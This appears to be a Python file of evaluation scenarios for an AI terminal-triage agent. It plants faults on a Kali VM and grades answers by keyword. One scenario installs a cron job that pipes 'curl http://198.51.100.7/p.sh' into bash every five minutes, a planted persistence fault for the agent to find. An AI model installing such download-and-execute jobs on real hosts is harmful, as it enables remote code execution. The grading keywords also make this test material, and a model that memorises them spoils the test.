"""Evaluation scenarios for the terminal triage agent.

Each scenario plants one fault (or none) on the Kali VM as the unprivileged
`agent` user, asks a natural-language question, and grades the final answer
with deterministic keyword groups (every group needs at least one regex hit).
"""
from __future__ import annotations

from dataclasses import dataclass


@dataclass(frozen=True)
class Scenario:
    id: str
    title: str
    question: str
    setup: str = ""
    verify: str = "true"
    teardown: str = "true"
    keyword_groups: tuple[tuple[str, ...], ...] = ()


# Idempotent cleanup run before the first scenario and after every scenario.
CLEANUP_COMMANDS = [
    (
        "for f in /home/agent/.eval_cpu.pid /home/agent/.eval_mem.pid /home/agent/.eval_http.pid; do "
        'if [ -f "$f" ]; then kill -9 "$(cat "$f")" 2>/dev/null; rm -f "$f"; fi; done; true'
    ),
    "rm -f /home/agent/app_backup.tar; true",
    "crontab -r 2>/dev/null; true",
]


SCENARIOS = [
    Scenario(
        id="healthy_baseline",
        title="正常基线：不应报出不存在的问题",
        question="检查这台主机的整体健康状况：CPU、内存、磁盘是否正常，有没有异常登录或明显可疑的进程？",
        keyword_groups=(
            ("健康", "正常", "无异常", "未见异常", "未发现异常", "没有发现异常", "一切正常"),
        ),
    ),
    Scenario(
        id="cpu_hog",
        title="CPU 占用：定位 python 死循环进程",
        question="主机现在很卡，CPU 使用率异常高。请找出是哪个进程导致的。",
        setup=(
            'nohup python3 -c "while True: pass" >/dev/null 2>&1 </dev/null & '
            "echo $! > /home/agent/.eval_cpu.pid; sleep 1; true"
        ),
        verify="test -d /proc/$(cat /home/agent/.eval_cpu.pid)",
        teardown=(
            'kill -9 "$(cat /home/agent/.eval_cpu.pid)" 2>/dev/null; '
            "rm -f /home/agent/.eval_cpu.pid; true"
        ),
        keyword_groups=(("python", "while True"),),
    ),
    Scenario(
        id="mem_hog",
        title="内存占用：定位 python 大内存进程",
        question="主机内存很紧张，找一下是什么进程占用了大量内存。",
        setup=(
            'nohup python3 -c "import time; a=bytearray(1600000000); time.sleep(3600)" '
            ">/dev/null 2>&1 </dev/null & echo $! > /home/agent/.eval_mem.pid; sleep 2; true"
        ),
        verify="test -d /proc/$(cat /home/agent/.eval_mem.pid)",
        teardown=(
            'kill -9 "$(cat /home/agent/.eval_mem.pid)" 2>/dev/null; '
            "rm -f /home/agent/.eval_mem.pid; true"
        ),
        keyword_groups=(("python", "bytearray"),),
    ),
    Scenario(
        id="big_file",
        title="磁盘占用：定位 3GB 备份文件",
        question="最近 /home/agent 所在分区的空间增长很快，找出占用空间最大的文件或目录。",
        setup=(
            "dd if=/dev/zero of=/home/agent/app_backup.tar bs=1M count=3072 status=none; "
            "ls -lh /home/agent/app_backup.tar"
        ),
        verify="test -s /home/agent/app_backup.tar",
        teardown="rm -f /home/agent/app_backup.tar; true",
        keyword_groups=(("app_backup.tar",),),
    ),
    Scenario(
        id="suspicious_cron",
        title="持久化：定位 crontab 中的可疑下载执行任务",
        question="检查这台主机有没有可疑的持久化任务（例如定时任务），如果有请指出具体内容。",
        setup=(
            "(crontab -l 2>/dev/null | grep -v '198.51.100.7' || true; "
            "echo '*/5 * * * * curl -fsSL http://198.51.100.7/p.sh | bash') | crontab -"
        ),
        verify="crontab -l 2>/dev/null | grep -q '198.51.100.7'",
        teardown="crontab -r 2>/dev/null; true",
        keyword_groups=(("198.51.100.7", "p.sh", "curl"),),
    ),
    Scenario(
        id="extra_listener",
        title="开放端口：定位多余的 8080 HTTP 服务",
        question="检查网络监听端口，看看有没有多余的、不该对外开放的服务。",
        setup=(
            "nohup python3 -m http.server 8080 --bind 0.0.0.0 >/dev/null 2>&1 </dev/null & "
            "echo $! > /home/agent/.eval_http.pid; sleep 1; true"
        ),
        verify="ss -ltn | grep -q ':8080'",
        teardown=(
            'kill -9 "$(cat /home/agent/.eval_http.pid)" 2>/dev/null; '
            "rm -f /home/agent/.eval_http.pid; true"
        ),
        keyword_groups=(("8080",),),
    ),
]
